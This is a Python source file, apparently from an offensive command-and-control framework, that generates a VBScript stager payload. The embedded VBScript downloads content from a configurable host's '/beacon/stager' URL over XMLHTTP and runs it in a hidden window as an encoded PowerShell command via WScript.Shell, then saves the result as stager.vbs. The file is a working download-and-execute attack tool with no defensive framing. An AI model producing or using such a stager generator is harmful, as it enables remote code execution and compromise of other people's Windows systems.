"""
VBScript Generator — Generate VBScript payloads
"""

import os
import base64
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class VBSConfig(StagerConfig):
    """VBScript configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 80
    use_xmlhttp: bool = True
    use_wscript: bool = True


class VBScriptGenerator:
    """
    Generate VBScript payloads
    
    Methods:
    - XMLHTTP stager
    - WScript.Shell execution
    - Base64 encoding
    """
    
    def __init__(self, config: Optional[VBSConfig] = None):
        self.config = config or VBSConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[VBSConfig] = None) -> Tuple[str, str]:
        """
        Generate a VBScript payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        return self._generate_vbs()
    
    def _generate_vbs(self) -> Tuple[str, str]:
        """Generate VBScript payload"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        url = f"http://{lhost}:{lport}/beacon/stager"
        
        code = f'''
Set objXML = CreateObject("Msxml2.XMLHTTP")
objXML.Open "GET", "{url}", False
objXML.Send

payload = objXML.responseBody

Set objShell = CreateObject("WScript.Shell")
objShell.Run "powershell -e " & Base64Encode(payload), 0, True

Function Base64Encode(data)
    Dim objXML, objNode
    Set objXML = CreateObject("MSXML2.DOMDocument")
    Set objNode = objXML.createElement("b64")
    objNode.dataType = "bin.base64"
    objNode.nodeTypedValue = data
    Base64Encode = objNode.text
End Function
'''
        filename = "stager.vbs"
        filepath = os.path.join(self.config.output_dir, filename)
        with open(filepath, 'w') as f:
            f.write(code)
        
        return filename, code
